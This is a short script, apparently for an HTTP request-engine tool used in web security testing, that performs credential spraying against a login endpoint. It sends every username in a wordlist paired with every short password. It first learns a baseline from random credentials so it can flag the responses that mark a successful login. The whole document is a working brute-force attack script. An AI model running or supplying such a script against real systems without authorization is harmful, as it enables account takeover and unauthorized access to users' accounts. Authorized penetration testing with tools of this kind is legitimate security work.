// Credential spray: target.req has two %s (username, then password); tries wordlists.usernames x wordlists.passwords_short and keeps responses unlike a random-credential baseline.
fn queue_requests(target, wordlists) {
    let engine = request_engine(#{ endpoint: target.endpoint, concurrent_connections: 5, requests_per_connection: 100 });
    for i in 3..8 { engine.queue(target.req, [randstr(i), randstr(i)], #{ learn: 1 }); }
    for user in wordlists.usernames {
        for pass in wordlists.passwords_short { engine.queue(target.req, [user, pass]); }
    }
}
fn handle_response(req, interesting) { if interesting { table.add(req); } }
